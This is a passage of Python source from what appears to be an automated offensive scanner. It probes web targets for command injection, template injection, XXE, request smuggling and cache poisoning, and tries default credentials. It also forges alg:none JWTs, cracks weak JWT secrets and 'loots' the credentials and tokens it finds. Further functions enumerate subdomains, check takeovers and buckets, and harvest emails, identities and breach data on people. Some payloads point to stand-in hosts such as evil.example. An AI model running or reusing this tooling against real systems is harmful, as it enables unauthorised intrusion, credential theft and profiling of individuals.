                return [{"kind": "finding", "sev": "high", "cwe": "CWE-94",
                         "title": f"SSTI ({engine}): {p}", "url": u,
                         "detail": f"{pl} → {want}", "evidence": d.body[:500],
                         "conf": 0.95, "chain": "ssti_rce",
                         "poc": f"curl -sk '{set_param(u, p, urllib.parse.quote(pl))}'"}]
    return []


def fb_cmdi(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:8]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        if base.block:
            continue
        for pl in CMDI_P:
            d = base.probe(pl)
            if d.sig in CMDI_SIG and not d.block:
                return [{"kind": "finding", "sev": "critical", "cwe": "CWE-78",
                         "title": f"Command injection: {p}", "url": u, "detail": pl,
                         "evidence": d.body[:600], "conf": 0.95, "chain": "rce_shell",
                         "poc": f"curl -sk '{set_param(u, p, urllib.parse.quote(pl))}'"}]
        for pl in CMDI_TIME:
            d = base.probe(pl)
            if d.sqli_time(4.5):
                return [{"kind": "finding", "sev": "critical", "cwe": "CWE-78",
                         "title": f"Blind command injection: {p}", "url": u, "detail": pl,
                         "evidence": f"Δt {d.time_delta:.1f}s", "conf": 0.85,
                         "chain": "rce_shell"}]
    return []


def fb_nosqli(ctx, target):
    for u, p, meth, fields, is_form in _targets(ctx, target)[:8]:
        if not is_form:
            continue
        base = Baseline(ctx.mission.net, u, p, meth,
                        {f: "x" for f in (fields or [])}).calibrate()
        for pl in NOSQL_P:
            d = base.probe(pl)
            if any(s in (d.body or "").lower() for s in NOSQL_SIG) and \
                    not any(s in (base.body or "").lower() for s in NOSQL_SIG):
                return [{"kind": "finding", "sev": "high", "cwe": "CWE-943",
                         "title": f"NoSQL injection bypass: {p}", "url": u, "detail": pl,
                         "evidence": d.body[:400], "conf": 0.78}]
    return []


def fb_ldapi(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:6]:
        base = Baseline(ctx.mission.net, u, p, meth, fields and {f: "test" for f in fields}).calibrate()
        for pl in LDAP_P:
            d = base.probe(pl)
            if d.sig in LDAP_SIG or (d.sim_low and not d.block and
                                     any(s in (d.body or "").lower() for s in LDAP_SIG)):
                return [{"kind": "finding", "sev": "medium", "cwe": "CWE-90",
                         "title": f"LDAP injection: {p}", "url": u, "detail": pl,
                         "evidence": d.body[:400], "conf": 0.7}]
    return []


def fb_crlf(ctx, target):
    for u, p, meth, fields, _ in _targets(ctx, target)[:6]:
        for pl in CRLF_P:
            r = _send(ctx, u, p, meth, fields, pl)
            if r.header("x-injected") or "x-injected" in (r.text or "")[:3000].lower():
                return [{"kind": "finding", "sev": "medium", "cwe": "CWE-93",
                         "title": f"CRLF injection: {p}", "url": u, "detail": pl,
                         "evidence": r.hdr_text()[:400], "conf": 0.88}]
    return []


def fb_xxe(ctx, target):
    forms = extract_forms(http(ctx, target).text or "", target)
    xml_forms = [f for f in forms if f["method"] == "POST"]
    for u, p, meth, fields, _ in _targets(ctx, target)[:6]:
        if meth != "POST":
            continue
        for pl in XXE_P:
            pl = pl.replace("COLLAB", ctx.mission.collab or "evil.example")
            r = ctx.mission.net.request(u, "POST", body=pl, headers=ct_headers("xml"),
                                        timeout=14)
            hit = sig_hit(r.text or "", XXE_SIG)
            if hit:
                return [{"kind": "finding", "sev": "high", "cwe": "CWE-611",
                         "title": "XXE (in-band file read)", "url": u,
                         "detail": f"param {p}", "evidence": r.text[:600], "conf": 0.9,
                         "poc": r.curl()}]
    return []


def fb_protopollute(ctx, target):
    out = []
    base = http(ctx, target).text or ""
    for qs in PROTO_P:
        u = f"{target}{'&' if '?' in target else '?'}{qs}"
        r = ctx.mission.net.get(u, timeout=10)
        if "ibrar" in (r.text or "") and "ibrar" not in base:
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-1321",
                        "title": "Prototype pollution (query)", "detail": qs, "url": u,
                        "evidence": r.text[:300], "conf": 0.6})
            break
    for jb in PROTO_JSON:
        r = ctx.mission.net.post(target, body=jb, headers=ct_headers("json"), timeout=10)
        if "ibrar" in (r.text or "") and "ibrar" not in base:
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-1321",
                        "title": "Prototype pollution (JSON body)", "detail": jb,
                        "url": target, "conf": 0.6})
            break
    return out


# ============================================================ auth / access
def fb_creds(ctx, target):
    out = []
    root = _b(ctx)
    for p in ("/admin", "/login", "/admin/login", "/administrator", "/manager/html",
              "/jenkins/", "/grafana/login", "/api/login"):
        u = root + p
        r = http(ctx, u, timeout=8)
        if r.status not in (200, 401, 403):
            continue
        if r.status == 401:
            for usr, pw in DEFAULT_CREDS[:12]:
                tok = base64.b64encode(f"{usr}:{pw}".encode()).decode()
                if ctx.mission.net.get(u, headers={"Authorization": f"Basic {tok}"},
                                       timeout=8).status == 200:
                    out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-1392",
                                "title": f"Default basic auth {usr}:{pw}", "url": u,
                                "evidence": "HTTP 200", "conf": 0.95,
                                "chain": "cred_reuse", "poc": f"curl -u {usr}:{pw} {u}"})
                    ctx.loot("cred", f"{usr}:{pw}", u)
                    return out
            continue
        if r.status == 200:
            if looks_login(r.text):
                ctx.mission.check_login(u, r.text)
            for usr, pw in DEFAULT_CREDS[:14]:
                d = {"username": usr, "user": usr, "email": usr, "login": usr,
                     "password": pw, "pass": pw, "pwd": pw}
                t = ctx.mission.net.post(u, body=form_body(d), headers=ct_headers("form"),
                                         timeout=8)
                low = (t.text or "").lower()
                if t.status in (301, 302) or any(k in low for k in
                                                 ("logout", "dashboard", "sign out",
                                                  "welcome", "my account")):
                    out.append({"kind": "finding", "sev": "high", "cwe": "CWE-1392",
                                "title": f"Default login {usr}:{pw}", "url": u,
                                "detail": f"HTTP {t.status}", "conf": 0.8,
                                "chain": "cred_reuse",
                                "poc": f"curl -sk -d 'user={usr}&pass={pw}' {u}"})
                    ctx.loot("cred", f"{usr}:{pw}", u)
                    return out
    return out


def fb_default_creds(ctx, target):
    return fb_creds(ctx, target)


def fb_bypass403(ctx, target):
    root = _b(ctx)
    cands = ["/admin", "/api/admin", "/dashboard", "/server-status", "/actuator/env"]
    out = []
    for path in cands:
        base = http(ctx, root + path, timeout=8)
        if base.status not in (401, 403):
            continue
        variants = []
        for pre in BYPASS_PREFIX[:6]:
            variants.append(root + pre + path.lstrip("/"))
        for suf in BYPASS_SUFFIX[:10]:
            variants.append(root + path + suf)
        for hname, hval in HOSTHDR:
            r = ctx.mission.net.get(root + path, headers={hname: hval}, timeout=8)
            if r.status == 200 and len(r.body) > 300:
                out.append({"kind": "finding", "sev": "high", "cwe": "CWE-425",
                            "title": f"403 bypass via header {hname}", "url": root + path,
                            "evidence": r.text[:300], "conf": 0.8,
                            "poc": f"curl -sk -H '{hname}: {hval}' {root + path}"})
                break
        for u in variants:
            if _stop(ctx):
                break
            r = ctx.mission.net.get(u, timeout=8)
            if r.status == 200 and len(r.body) > 300:
                out.append({"kind": "finding", "sev": "high", "cwe": "CWE-425",
                            "title": f"403 bypass via path trick: {u.split(path)[-1]}",
                            "url": u, "evidence": r.text[:300], "conf": 0.8,
                            "poc": f"curl -sk --path-as-is '{u}'"})
                break
    return out


def fb_authbypass(ctx, target):
    out = fb_bypass403(ctx, target)
    r = http(ctx, _b(ctx), timeout=10)
    if r.status == 200 and len(r.body) > 800 and looks_login(r.text):
        for hname, hval in HOSTHDR[:8]:
            rr = ctx.mission.net.get(_b(ctx) + "/admin", headers={hname: hval}, timeout=8)
            if rr.status == 200 and len(rr.body) > 400 and not looks_login(rr.text):
                out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-287",
                            "title": f"Possible auth bypass via {hname}", "url": _b(ctx),
                            "conf": 0.6})
                break
    return out


def fb_jwt(ctx, target):
    r = ctx.mission.sreq(target, timeout=12)
    toks = re.findall(r"eyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]{4,}", r.text or "")
    for h in r.all_headers("set-cookie"):
        toks += re.findall(r"eyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]{4,}", h or "")
    for h in r.headers.values():
        if isinstance(h, str):
            toks += re.findall(r"eyJ[\w-]{8,}\.[\w-]{8,}\.[\w-]{4,}", h)
    if not toks:
        return []
    tok = toks[0]
    try:
        head = json.loads(base64.urlsafe_b64decode(tok.split(".")[0] + "=="))
        body = json.loads(base64.urlsafe_b64decode(tok.split(".")[1] + "=="))
    except Exception:
        return []
    out = [{"kind": "info", "title": "JWT found", "detail": f"alg={head.get('alg')}",
            "evidence": tok[:140], "url": target, "conf": 0.9}]
    ctx.loot("jwt", "token", tok)

    def b64(d):
        return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()
                                        ).decode().rstrip("=")
    if str(head.get("alg", "")).lower() != "none":
        forged = f"{b64({'alg': 'none', 'typ': 'JWT'})}.{b64(body)}."
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-347",
                    "title": "JWT alg:none forgery candidate", "evidence": forged[:140],
                    "url": target, "conf": 0.6, "chain": "jwt_forge",
                    "poc": f"curl -sk -H 'Authorization: Bearer {forged}' {target}"})
    if str(head.get("alg", "")).startswith("HS"):
        msg = f"{tok.split('.')[0]}.{tok.split('.')[1]}".encode()
        for w in JWT_WEAK:
            sig = base64.urlsafe_b64encode(hmac.new(w.encode(), msg, hashlib.sha256)
                                           .digest()).decode().rstrip("=")
            if hmac.compare_digest(sig, tok.split(".")[2]):
                out.append({"kind": "finding", "sev": "critical", "cwe": "CWE-321",
                            "title": "JWT weak HMAC secret", "detail": f"secret={w!r}",
                            "url": target, "conf": 0.99, "chain": "jwt_forge",
                            "poc": "hashcat -m 16500 jwt.txt rockyou.txt"})
                ctx.loot("jwt", "secret", w)
                break
    kid = head.get("kid")
    if isinstance(kid, str) and not any(s in kid for s in ("/", "\\")):
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-347",
                    "title": "JWT kid path traversal candidate", "detail": kid,
                    "url": target, "conf": 0.5})
    if any(k in head for k in ("jku", "x5u")):
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-347",
                    "title": "JWT remote key (jku/x5u) present",
                    "detail": str(head.get("jku") or head.get("x5u"))[:120],
                    "url": target, "conf": 0.55})
    return out


def fb_jwt_attack(ctx, target):
    return fb_jwt(ctx, target)


def fb_idor(ctx, target):
    ids = re.findall(r"/(\d{1,8})(?=/|$|\?)", target)
    if not ids:
        return []
    bid = ids[0]
    out = []
    base = ctx.mission.net.get(target, timeout=10)
    for delta in (-2, -1, 1, 2, 100, 1000):
        nid = str(max(1, int(bid) + delta))
        u = target.replace(f"/{bid}", f"/{nid}", 1)
        r = ctx.mission.net.get(u, timeout=8)
        if r.status == 200 and len(r.body) > 100 and similarity(base.text, r.text) < 0.97:
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-639",
                        "title": f"IDOR candidate: {bid}→{nid}", "url": u,
                        "evidence": r.text[:250], "conf": 0.6, "poc": f"curl -sk '{u}'"})
            break
    return out


def fb_massassign(ctx, target):
    for u, p, meth, fields, is_form in _targets(ctx, target)[:6]:
        if not is_form:
            continue
        d = {f: "x" for f in (fields or [])}
        for k, v in MASSASSIGN:
            d2 = dict(d)
            d2[k] = v
            r = ctx.mission.net.post(u, body=form_body(d2), headers=ct_headers("form"),
                                     timeout=10)
            low = (r.text or "").lower()
            if any(t in low for t in ("admin", "role", "pro", "verified", "enterprise")) \
                    and r.status in (200, 201, 302):
                return [{"kind": "finding", "sev": "medium", "cwe": "CWE-915",
                         "title": f"Mass assignment candidate: {k}", "url": u,
                         "detail": v, "evidence": r.text[:300], "conf": 0.55}]
    return []


def fb_ratelimit(ctx, target):
    forms = [f for f in extract_forms(http(ctx, target).text or "", target)
             if f["password"]]
    if not forms:
        return []
    u = forms[0]["url"]
    codes = []
    for _ in range(8):
        r = ctx.mission.net.post(u, body=form_body(
            {f: "x" for f in forms[0]["fields"]}), headers=ct_headers("form"), timeout=10)
        codes.append(r.status)
    if all(c in (200, 401, 403) for c in codes):
        return [{"kind": "finding", "sev": "medium", "cwe": "CWE-307",
                 "title": "No rate limit on login (8 rapid attempts)",
                 "url": u, "evidence": str(codes), "conf": 0.7}]
    return []


# ============================================================ protocol / cache
def fb_smuggle(ctx, target):
    p = urllib.parse.urlparse(target)
    host = p.hostname
    tls = p.scheme == "https"
    port = p.port or (443 if tls else 80)
    path = p.path or "/"
    out = []
    for name, tpl in SMUGGLE_PROBES.items():
        if _stop(ctx):
            break
        pl = tpl.format(host=host, path=path)
        raw = raw_http(host, port, pl, tls=tls, timeout=9)
        if not raw:
            continue
        first = raw.split("\r\n")[0]
        if "ibrar404" in raw or first.count("HTTP/") > 1:
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-444",
                        "title": f"Request smuggling anomaly ({name})", "url": target,
                        "evidence": raw[:500], "conf": 0.55})
        elif " 400 " in first or " 501 " in first:
            out.append({"kind": "info", "title": f"smuggling probe rejected ({name})",
                        "detail": first[:100], "url": target, "conf": 0.4})
    return out


def fb_cachepoison(ctx, target):
    canary = marker("cp")
    out = []
    for k, v in (("X-Forwarded-Host", f"{canary}.evil.example"),
                 ("X-Host", f"{canary}.evil.example"),
                 ("X-Forwarded-Server", canary),
                 ("X-Original-URL", f"/{canary}")):
        ctx.mission.net.get(target, headers={k: v}, timeout=10)
        r = ctx.mission.sreq(target, timeout=10)
        if canary in (r.text or "") or canary in (r.header("location") or ""):
            out.append({"kind": "finding", "sev": "high", "cwe": "CWE-525",
                        "title": f"Cache poisoning via {k}", "detail": v, "url": target,
                        "evidence": r.text[:300], "conf": 0.7,
                        "poc": f"curl -sk -H '{k}: {v}' {target}"})
            break
    # cache deception
    for suf in ("/x.css", "/x.js", "/x.png", "/x.ico"):
        u = _b(ctx) + suf
        r = ctx.mission.net.get(u, timeout=10)
        if r.status == 200 and "text/html" in r.header("content-type", ""):
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-525",
                        "title": "Cache deception candidate", "url": u,
                        "evidence": r.header("content-type"), "conf": 0.5})
            break
    return out


def fb_hostheader(ctx, target):
    out = []
    base = http(ctx, target).text or ""
    for hname, hval in HOSTHDR[:6]:
        r = ctx.mission.net.get(target, headers={hname: hval}, timeout=10)
        if hval in (r.text or "") and hval not in base:
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-20",
                        "title": f"Host header injection via {hname}", "url": target,
                        "evidence": r.text[:300], "conf": 0.7,
                        "poc": f"curl -sk -H '{hname}: {hval}' {target}"})
            break
    return out


# ============================================================ graphql / api
def fb_graphql(ctx, target):
    out = []
    for path in ("/graphql", "/graphiql", "/api/graphql", "/v1/graphql", "/query"):
        u = _b(ctx) + path
        r = ctx.mission.net.post(u, body='{"query":"{__schema{types{name}}}"}',
                                 headers=ct_headers("json"), timeout=12)
        if r.status == 200 and "__schema" in (r.text or ""):
            out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-200",
                        "title": "GraphQL introspection enabled", "url": u,
                        "evidence": r.text[:600], "conf": 0.95,
                        "chain": "graphql_introspect", "poc": r.curl()})
            ctx.save("graphql_schema", r.text[:200000])
            break
    return out


def fb_graphql_deep(ctx, target):
    out = fb_graphql(ctx, target)
    if not out:
        return out
    u = out[0]["url"]
    probes = [('{"query":"{__typename}"}', "typename"),
              ('{"query":"query{__schema{mutationType{name}}}"}', "mutationType"),
              ('{"query":"{a:__typename b:__typename}"}', "aliasing"),
              ('{"query":"query{__type(name:\\"User\\"){fields{name}}}"}', "User type")]
    for body, label in probes:
        r = ctx.mission.net.post(u, body=body, headers=ct_headers("json"), timeout=12)
        if r.status == 200 and "data" in (r.text or ""):
            out.append({"kind": "info", "title": f"GraphQL {label} ok", "url": u,
                        "evidence": r.text[:250], "conf": 0.8})
    r = ctx.mission.net.post(u, body='{"query":"{__schema{mutationType{name}}}"}',
                             headers=ct_headers("json"), timeout=12)
    if "mutationType" in (r.text or "") and '"name":null' not in (r.text or ""):
        out.append({"kind": "finding", "sev": "low", "cwe": "CWE-200",
                    "title": "GraphQL mutations exposed", "url": u, "conf": 0.7})
    return out


def fb_openapi_parse(ctx, target):
    out = []
    for p in ("/openapi.json", "/swagger.json", "/v2/api-docs", "/v3/api-docs"):
        r = http(ctx, _b(ctx) + p, timeout=10)
        spec = r.json()
        if not isinstance(spec, dict):
            continue
        paths = spec.get("paths") or {}
        for path, ops in list(paths.items())[:120]:
            for meth in ops:
                if meth.lower() not in ("get", "post", "put", "patch", "delete"):
                    continue
                params = [pp.get("name") for pp in (ops[meth].get("parameters") or [])
                          if isinstance(pp, dict)]
                out.append({"kind": "path", "url": _b(ctx) + path, "status": 0, "len": 0,
                            "method": meth.upper(), "params": params})
        if spec.get("servers"):
            for s in spec["servers"][:5]:
                out.append({"kind": "info", "title": "api server", "detail": str(s.get("url")),
                            "url": _b(ctx)})
        break
    return out


# ============================================================ dns / domain
def fb_subenum(ctx, target):
    dom = ctx.domain(target)
    names = set()
    sources = [f"https://crt.sh/?q=%25.{dom}&output=json",
               f"https://api.hackertarget.com/hostsearch/?q={dom}",
               f"https://rapiddns.io/subdomain/{dom}?full=1",
               f"https://otx.alienvault.com/api/v1/indicators/domain/{dom}/passive_dns",
               f"https://api.certspotter.com/v1/issuances?domain={dom}&include_subdomains=true&expand=dns_names",
               f"https://jldc.me/anubis/subdomains/{dom}"]
    for src in sources:
        if _stop(ctx):
            break
        r = fetch(src, timeout=25, ttl=3600)
        if not r.text:
            continue
        if "crt.sh" in src or "certspotter" in src:
            try:
                data = r.json() or []
                for row in data:
                    vals = row.get("name_value") or " ".join(row.get("dns_names") or [])
                    for n in str(vals).replace(",", "\n").split("\n"):
                        n = n.strip().lower().lstrip("*.")
                        if n.endswith(dom):
                            names.add(n)
            except Exception:
                pass
        elif "hackertarget" in src:
            for line in r.text.splitlines():
                if "," in line and dom in line:
                    names.add(line.split(",")[0].strip().lower())
        elif "otx" in src:
            try:
                for rec in ((r.json() or {}).get("passive_dns") or []):
                    h = str(rec.get("hostname") or "").lower()
                    if h.endswith(dom):
                        names.add(h)
            except Exception:
                pass
        elif "anubis" in src:
            try:
                for h in (r.json() or []):
                    if str(h).lower().endswith(dom):
                        names.add(str(h).lower())
            except Exception:
                pass
        else:
            for m in re.finditer(r"\b([a-z0-9_.-]+\." + re.escape(dom) + r")\b", r.text.lower()):
                names.add(m.group(1))
    for w in ctx.words("subs")[:400]:
        names.add(f"{w}.{dom}")
    names.discard(dom)
    out = []
    for n in sorted(names)[:140]:
        if _stop(ctx):
            break
        ip = doh_resolve_host(n)
        if ip:
            out.append({"kind": "host", "host": n, "ip": ip})
    ctx.log(f"subenum: {len(out)} live subdomains / {len(names)} names")
    return out


def fb_dnsrec(ctx, target):
    dom = ctx.domain(target)
    out = []
    for t in ("A", "AAAA", "MX", "NS", "TXT", "CNAME", "SOA", "CAA", "SRV"):
        for a in doh(dom, t):
            out.append({"kind": "info", "title": f"DNS {t}", "detail": str(a)})
    txt = " ".join(o["detail"] for o in out if o["title"] == "DNS TXT").lower()
    if out and "v=spf1" not in txt:
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-290",
                    "title": "Missing SPF", "url": dom, "conf": 0.85})
    dm = " ".join(doh(f"_dmarc.{dom}", "TXT")).lower()
    if "v=dmarc1" not in dm:
        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-290",
                    "title": "Missing DMARC", "url": dom, "conf": 0.85})
    if "v=dmarc1" in dm and "p=none" in dm:
        out.append({"kind": "finding", "sev": "low", "cwe": "CWE-290",
                    "title": "DMARC policy none", "url": dom, "conf": 0.8})
    for d in doh(dom, "TXT"):
        if str(d).startswith("v=spf1") and ("+all" in str(d) or " ?all" in str(d)):
            out.append({"kind": "finding", "sev": "low", "cwe": "CWE-290",
                        "title": "Permissive SPF", "detail": str(d)[:160], "url": dom,
                        "conf": 0.8})
    return out


def fb_dnsx(ctx, target):
    return fb_dnsrec(ctx, target)


def fb_doh_resolve(ctx, target):
    dom = ctx.domain(target)
    return [{"kind": "info", "title": "A record", "detail": str(a), "url": dom}
            for a in doh(dom, "A")]


def fb_crtsh_json(ctx, target):
    dom = ctx.domain(target)
    r = fetch(f"https://crt.sh/?q=%25.{dom}&output=json", timeout=35, ttl=3600)
    out, seen = [], set()
    try:
        rows = r.json() or []
    except Exception:
        return out
    for row in rows[:500]:
        for n in str(row.get("name_value", "")).split("\n"):
            n = n.strip().lower().lstrip("*.")
            if n.endswith(dom) and n not in seen:
                seen.add(n)
                out.append({"kind": "host", "host": n, "ip": ""})
    ctx.log(f"crtsh: {len(out)} names")
    return out


def fb_urlscan(ctx, target):
    dom = ctx.domain(target)
    r = fetch(f"https://urlscan.io/api/v1/search/?q=domain:{dom}&size=100", ttl=3600)
    out = []
    for res in ((r.json() or {}).get("results") or [])[:100]:
        u = ((res.get("page") or {}).get("url") or "").strip()
        if u:
            out.append({"kind": "info", "title": "urlscan", "detail": u, "url": u})
    return out


def fb_otx(ctx, target):
    dom = ctx.domain(target)
    r = fetch(f"https://otx.alienvault.com/api/v1/indicators/domain/{dom}/passive_dns", ttl=3600)
    out = []
    for rec in ((r.json() or {}).get("passive_dns") or [])[:150]:
        h = str(rec.get("hostname") or "")
        if h:
            out.append({"kind": "info", "title": "otx host", "detail": h,
                        "evidence": f"A {rec.get('address')}", "url": f"https://{h}"})
    return out


def fb_wayback_urls(ctx, target):
    dom = ctx.domain(target)
    r = fetch("https://web.archive.org/cdx/search/cdx?url=*." + dom +
              "/*&output=json&collapse=urlkey&limit=900&fl=original", timeout=45, ttl=3600)
    try:
        urls = [x[0] for x in (r.json() or [])[1:] if x]
    except Exception:
        return []
    juicy = [u for u in urls if any(k in u.lower() for k in
              ("?", ".bak", ".sql", ".zip", ".env", "admin", "api", "debug",
               "config", "backup", ".git", "swagger", "graphql", "token", "key"))]
    out = [{"kind": "info", "title": "wayback url", "detail": u, "url": u}
           for u in urls[:100]]
    out += [{"kind": "finding", "sev": "low", "cwe": "CWE-200",
             "title": f"archived juicy: {u.split('?')[0][-60:]}", "url": u,
             "evidence": "wayback", "conf": 0.6} for u in juicy[:30]]
    return out


def fb_wayback_params(ctx, target):
    dom = ctx.domain(target)
    r = fetch("https://web.archive.org/cdx/search/cdx?url=*." + dom +
              "/*&output=json&collapse=urlkey&limit=2000&fl=original", timeout=45, ttl=3600)
    try:
        urls = [x[0] for x in (r.json() or [])[1:] if x]
    except Exception:
        return []
    params = set()
    for u in urls:
        params.update(extract_params(u))
    if not params:
        return []
    return [{"kind": "finding", "sev": "medium", "cwe": "CWE-200",
             "title": "Parameters harvested from archive", "detail": f"{len(params)} names",
             "url": dom, "evidence": ", ".join(sorted(params)[:100]), "conf": 0.85}]


def fb_rdap(ctx, target):
    dom = ctx.domain(target)
    d = fetch(f"https://rdap.org/domain/{dom}", ttl=86400).json() or {}
    out = []
    for ev in (d.get("events") or []):
        out.append({"kind": "info", "title": f"whois {ev.get('eventAction')}",
                    "detail": str(ev.get("eventDate")), "url": dom})
    for ent in (d.get("entities") or []):
        for v in (ent.get("vcardArray") or [[], []])[1]:
            if v and v[0] in ("fn", "email") and len(v) > 3:
                out.append({"kind": "info", "title": f"rdap {v[0]}", "detail": str(v[3]),
                            "url": dom})
    return out


def fb_whoislite(ctx, target):
    dom = ctx.domain(target)
    try:
        s = socket.create_connection(("whois.iana.org", 43), timeout=10)
        s.sendall((dom + "\r\n").encode())
        data = b""
        while True:
            c = s.recv(4096)
            if not c:
                break
            data += c
        s.close()
        return [{"kind": "info", "title": "whois", "detail": dom,
                 "evidence": data.decode("utf-8", "ignore")[:3000]}]
    except Exception:
        return []


# ============================================================ TLS
def fb_tlsaudit(ctx, target):
    host = ctx.host(target)
    ip = doh_resolve_host(host) or host
    out = []
    try:
        with socket.create_connection((ip, 443), timeout=10) as s:
            with ssl_ctx().wrap_socket(s, server_hostname=host) as ss:
                cert = ss.getpeercert()
                fp = hashlib.sha256(ss.getpeercert(binary_form=True)).hexdigest()
                sans = [v for k, v in cert.get("subjectAltName", ()) if k == "DNS"]
                out.append({"kind": "info", "title": "TLS certificate",
                            "detail": f"{ss.version()} sha256:{fp[:32]}",
                            "evidence": "SAN: " + ", ".join(sans[:20])})
                try:
                    exp = datetime.strptime(cert["notAfter"], "%b %d %H:%M:%S %Y %Z")
                    days = (exp - datetime.utcnow()).days
                    if days < 0:
                        out.append({"kind": "finding", "sev": "high", "cwe": "CWE-298",
                                    "title": "Certificate expired", "detail": f"{days}d",
                                    "conf": 0.99})
                    elif days < 21:
                        out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-298",
                                    "title": "Certificate expiring", "detail": f"{days}d",
                                    "conf": 0.9})
                except Exception:
                    pass
                if cert.get("issuer") == cert.get("subject"):
                    out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-295",
                                "title": "Self-signed certificate", "conf": 0.95})
    except Exception as e:
        out.append({"kind": "info", "title": "TLS",
                    "detail": f"no TLS ({e.__class__.__name__})"})
        return out
    for proto in ("TLSv1", "TLSv1_1"):
        tv = getattr(ssl.TLSVersion, proto, None)
        if tv is None:
            continue
        try:
            c2 = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
            c2.check_hostname = False
            c2.verify_mode = ssl.CERT_NONE
            c2.minimum_version = c2.maximum_version = tv
            with socket.create_connection((ip, 443), timeout=6) as s:
                with c2.wrap_socket(s, server_hostname=host):
                    out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-327",
                                "title": f"Legacy {proto} enabled", "conf": 0.95})
        except Exception:
            pass
    return out


def fb_tls_deep(ctx, target):
    return fb_tlsaudit(ctx, target)


# ============================================================ takeover
def fb_takeover(ctx, target):
    out = []
    names = list(ctx.subdomains)[:60] or [ctx.host(target)]
    for h in names:
        if _stop(ctx):
            break
        chain = []
        cur = h
        for _ in range(4):
            cn = doh(cur, "CNAME")
            if not cn:
                break
            cur = str(cn[0]).rstrip(".")
            chain.append(cur)
        joined = " ".join(chain).lower()
        if not joined:
            continue
        for svc, sig in TAKEOVER_FP.items():
            if svc in joined:
                r = http(ctx, f"https://{h}", timeout=12)
                body = (r.text or "").lower()
                if sig.lower() in body or r.status in (404, 410) or len(body) < 900:
                    out.append({"kind": "finding", "sev": "high", "cwe": "CWE-350",
                                "title": f"Subdomain takeover: {h}", "url": f"https://{h}",
                                "detail": f"CNAME → {svc}", "evidence": r.text[:300],
                                "conf": 0.9, "chain": "takeover_claim",
                                "poc": f"dig CNAME {h} +short"})
                    ctx.loot("takeover", h, svc)
                    break
    return out


def fb_takeover_verify(ctx, target):
    return fb_takeover(ctx, target)


# ============================================================ cloud storage
def fb_cloudstorage(ctx, target):
    dom = ctx.domain(target).replace(".", "-")
    base = ctx.domain(target).split(".")[0]
    words = {base, dom, f"{base}-dev", f"{base}-prod", f"{base}-staging", f"{base}-backup",
             f"{base}-assets", f"{base}-static", f"{base}-media", f"{base}-cdn",
             f"{base}-data", f"{base}-files", f"{base}-logs"}
    out = []
    for w in list(words)[:10]:
        if _stop(ctx):
            break
        for url, label in ((f"https://{w}.s3.amazonaws.com/", "S3"),
                           (f"https://storage.googleapis.com/{w}/", "GCS"),
                           (f"https://{w}.blob.core.windows.net/?comp=list", "Azure")):
            r = ctx.mission.net.get(url, timeout=10)
            body = r.text or ""
            if r.status == 200 and ("<ListBucketResult" in body or "<EnumerationResults" in body
                                    or "<Contents>" in body):
                out.append({"kind": "finding", "sev": "medium", "cwe": "CWE-732",
                            "title": f"{label} bucket listable: {w}", "url": url,
                            "evidence": body[:400], "conf": 0.9})
            elif "NoSuchBucket" in body or "does not exist" in body:
                out.append({"kind": "info", "title": f"{label} bucket free: {w}",
                            "detail": "claimable", "url": url, "conf": 0.6})
    return out


# ============================================================ OSINT bridges
def fb_presence(ctx, target):
    d = Dossier(target, "id")
    try:
        _presence(ctx, d, target, ctx.log)
    except Exception:
        return []
    out = []
    for sec in ("profiles", "identity", "emails", "notes"):
        for it in d.sections.get(sec, []):
            out.append({"kind": "info", "title": f"presence {sec}", "detail": it["v"],
                        "url": it["v"] if sec == "profiles" else "",
                        "evidence": it["m"]})
    return out


def fb_github_deep(ctx, target):
    d = Dossier(target, "id")
    try:
        _github_deep(ctx, d, target, ctx.log)
    except Exception:
        return []
    out = [{"kind": "info", "title": "github email", "detail": e} for e in d.get("emails")]
    out += [{"kind": "info", "title": "github identity", "detail": i} for i in d.get("identity")]
    out += [{"kind": "info", "title": "github url", "detail": u} for u in d.get("urls")]
    return out


def fb_email_intel(ctx, target):
    d = Dossier(target, "email")
    try:
        _email_intel(ctx, d, target, ctx.log)
    except Exception:
        return []
    out = []
    for sec in ("notes", "profiles", "urls", "breach", "identity"):
        for it in d.sections.get(sec, []):
            sev = "medium" if sec == "breach" else "info"
            out.append({"kind": "info" if sev == "info" else "finding", "sev": sev,
                        "title": f"email {sec}: {it['v'][:60]}", "detail": it["v"],
                        "evidence": it["m"], "conf": 0.8, "cwe": "CWE-200"})
    return out


def fb_email_pivot(ctx, target):
    return fb_email_intel(ctx, target)


def fb_email_verify(ctx, target):
    dom = target.split("@")[-1]
    mx = doh(dom, "MX")
    if not mx:
        return [{"kind": "finding", "sev": "low", "cwe": "CWE-200",
                 "title": "Domain has no MX", "detail": dom, "conf": 0.8}]
    try:
        mxs = str(mx[0]).split()[-1].rstrip(".")
        s = socket.create_connection((mxs, 25), timeout=10)
        s.settimeout(8)
        s.recv(1024)
        resp = ""
        for cmd in (f"HELO ibrar.local\r\n", f"MAIL FROM:<v@{dom}>\r\n",
                    f"RCPT TO:<{target}>\r\n"):
            s.sendall(cmd.encode())
            resp = s.recv(1024).decode("utf-8", "ignore")
        s.sendall(b"QUIT\r\n")
        s.close()
        ok = resp.startswith("250")
